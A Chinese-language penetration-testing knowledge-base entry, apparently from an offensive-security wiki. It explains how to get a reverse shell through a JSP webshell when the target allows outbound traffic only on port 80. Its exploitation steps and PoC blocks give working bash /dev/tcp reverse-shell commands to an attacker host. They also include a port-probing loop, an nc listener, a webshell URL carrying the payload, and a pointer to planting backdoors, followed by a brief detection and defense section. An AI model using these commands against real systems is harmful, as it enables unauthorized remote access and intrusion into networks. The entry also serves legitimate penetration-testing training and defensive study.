---
id: web-java-rce-revshell-egress-only-80-port-listener
title: 出站仅放行 80 端口时的反弹 Shell：JSP 命令执行反复不回连，改用 80 端口监听 + /dev/tcp 指向 80 才通
type: scenario
domain: web
path: web/java/rce
technique: revshell-egress-port-80-listener-selection
tags:
- rce
- revshell
- egress-bypass
- port-restriction
- firewall
- bash
- dev-tcp
- linux
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1294
  verified_at: '2026-12-15T06:36:24+08:00'
  notes: 已对照原文核对：出站仅放行 80 端口导致高位端口反弹不回连，改 80 监听+/dev/tcp 80 成功；探测步骤为合理补充，原文未给出具体探测命令。未实际复现。
url: /docs/web/java/rce/web-java-rce-revshell-egress-only-80-port-listener/
draft: false
kb_aliases:
- 反弹 shell 端口受限
- 仅放行 80 端口 反弹
- 出站只有 80 端口
- /dev/tcp 80 端口 反弹 shell
- 反弹 shell 不回连排查
- 80 端口监听 反弹 shell
---

## 一句话结论

通过 JSP webshell 用 `bash -i >& /dev/tcp/IP/PORT 0>&1` 反弹多次不成功，不一定是目标不出网：若主机出站策略只放行外网 80 端口，非 80 端口连不出去；把攻击端监听换到 80 端口、payload 端口同步改成 80，再执行一次即成功拿到交互 shell。

## 原理

- `bash -i >& /dev/tcp/<IP>/<端口> 0>&1` 由 bash 解析 `/dev/tcp/` 假文件系统直接发起 connect()，不走任何外部程序；能否成功只取决于目标到攻击机「该目的端口」的 TCP 出站是否被放行。
- 防火墙/安全组出站白名单常按「目的端口」配置：默认拒绝、只放行 80/443（允许 Web 出站）。被拒端口的表现是 RST（立刻失败）或 SYN 被静默丢弃（connect 卡住直到超时）——两者都表现为「反弹不成功」，容易误判为目标不出网。
- 把监听端口换到 80 等于复用已有放行规则：目标发出的是一条目的端口 80 的普通 TCP 连接，防火墙照常放行；只要 payload 端口与监听端口同步改成 80，其余不变。
- 定位方法（排查思路）：在目标上对攻击机多个端口做出站连通性测试，只有 80 能连、其余超时/拒绝，即可确认是「按端口过滤」而不是「完全不出网」；原文即「执行反弹几次一直不成功，最后通过测试确认该主机对端口访问进行了限制，只能访问外网 80 端口」。
- 排查时还需排除另一种「反弹失败」：若命令是通过 Java `Runtime.exec(String)` 传入的单个字符串，重定向和空格会被 StringTokenizer 拆散，`bash -i` 根本起不来，见 [[web-java-rce-runtime-exec-string-tokenizer-bash-revshell]]。

## 触发条件

- 已获得 Linux 目标的 webshell/命令执行，目标有 bash 且编译时带 `/dev/tcp` 支持。
- 目标可出网但出站按端口过滤，仅放行 80（或 80/443）。
- 攻击机有公网 IP 且可用 root 在 80 端口监听（防火墙/安全组放行入站）。
- 目标到攻击机的 80 端口确实可达（NAT/云安全组均需允许）。

## 利用步骤

1. 在 VPS 上常规监听高位端口：`nc -lvnp 4444`。
2. 经 webshell 执行 `bash -i >& /dev/tcp/<VPS>/4444 0>&1`（URL 编码放 `cmd` 参数），多次尝试均无回连。
3. 在目标上做端口出站测试（如 `for p in ...; do timeout 3 bash -c "echo > /dev/tcp/<VPS>/$p" ...; done`），确认只有 80 端口可连，其他端口超时/拒绝。
4. VPS 改在 80 端口监听：`nc -lvnp 80`（root；确认本机 80 未被占用）。
5. 目标再次执行 `bash -i >& /dev/tcp/<VPS>/80 0>&1`，即收到交互式 shell（原文据此成功，随后 `ifconfig` 发现多网段内网，转入内网渗透）。
6. （可选）继续用该机做跳板或留后门，见 [[pentest-persistence-tinyshell-backdoor-rename-bash-rc-local]]。

## PoC

```text
# 1) 常规高位端口反弹（被出站策略拦，无回连）
bash -i >& /dev/tcp/ATTACKER/4444 0>&1

# 2) 目标上探测哪些目的端口可出
for p in 22 80 443 4444 8080; do
  timeout 3 bash -c "echo > /dev/tcp/ATTACKER/$p" 2>/dev/null && echo "$p open" || echo "$p blocked"
done

# 3) 改用 80 端口：攻击端监听
nc -lvnp 80

# 4) 目标端 payload 端口改为 80
bash -i >& /dev/tcp/ATTACKER/80 0>&1
```

```text
# 经 JSP webshell 的 URL 形式（原文视角，实际需 URL 编码）：
http://target/axis2/2.jsp?cmd=bash -i >& /dev/tcp/ATTACKER/80 0>&1
# 若该 JSP 用 Runtime.exec(String)，先排除 StringTokenizer 分词问题
```

## 变体与关联

- 可替换为其他放行端口：443、8080、8443 等被出站策略放行的端口同理可用；若出站只允许 HTTP(S) 且做协议检测，则需把 shell 放进 HTTP 通道（webshell 回显、HTTP 隧道、CDN 反代等）。
- 端口受限下的其他通道：完全不出网/仅入站时用正向 bind shell 或 HTTP 隧道，见 [[pentest-c2-abptts-http-tunnel-forward-bind-beacon-egress-blocked]]；frp 隧道的出网端口选择见 [[pentest-lateral-movement-frp-egress-allowed-port-selection]]。
- 反弹 payload 构造基础：[[web-java-rce-runtime-exec-string-tokenizer-bash-revshell]]、[[web-java-rce-socket-revshell-stream-pump]]、[[web-java-rce-openssl-s-client-keylogfile-encrypted-revshell]]。
- 边界：若 80/443 均被阻断则完全不出网，需换非网络通道（DNS/ICMP 隧道）或正向连接；若攻击机 80 被 web 服务占用，可先停服务或用端口转发前置。

## 检测与防御

- 检测：主机向公网 IP 目的端口 80 的长连接/交互流量（非 HTTP 协议特征）；webshell 子进程派生 `bash -i`；出站目的地址不在业务白名单；`/dev/tcp` 特征命令。
- 防御：出站白名单绑定目的地址（域名/IP）而非只按端口放行，80 出站走统一 HTTP 代理并做域名/SNI 校验；Web 目录禁写、删除业务上传漏洞入口（如本链前一步的 webshell）；对主机进程与外连做 EDR 监控。
- 修复：收紧出站策略；关闭无必要的公网入站口；及时修补获取初始 shell 的漏洞，使链的起点不复存在。
